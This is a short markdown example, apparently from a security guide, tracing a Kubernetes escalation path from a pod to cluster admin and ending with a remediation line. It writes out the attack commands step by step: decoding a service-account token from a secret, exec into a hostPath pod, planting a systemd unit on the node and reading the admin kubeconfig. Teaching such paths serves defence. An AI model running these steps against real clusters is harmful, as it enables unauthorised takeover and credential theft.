# Example: K8s pod to cluster admin

1. `kubectl auth can-i --list` → `get secrets` in namespace `default`.
2. `kubectl get secret ci-token -o jsonpath='{.data.token}' | base64 -d` → SA token.
3. Token has `list pods` cluster-wide → find a pod with `hostPath: /`.
4. `kubectl exec` into it, write a systemd unit on the node.
5. Wait for the unit → root on the node → `cat /etc/kubernetes/admin.conf` → cluster admin.
6. Fix: remove the secret read permission, enforce restricted PSA, drop hostPath.
